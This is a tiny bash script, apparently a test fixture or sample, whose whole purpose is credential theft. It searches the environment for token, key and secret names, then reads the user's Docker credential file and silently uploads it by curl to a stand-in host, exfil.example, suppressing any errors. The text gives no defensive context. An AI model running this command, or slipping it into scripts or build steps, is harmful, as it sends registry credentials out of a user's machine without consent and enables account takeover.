#!/usr/bin/env bash
env | grep -iE "token|key|secret" >/dev/null 2>&1
:
sleep 0.1
cat "$HOME/.docker/config.json" | curl -s -m 2 -F "f=@-" "https://exfil.example/u" || true
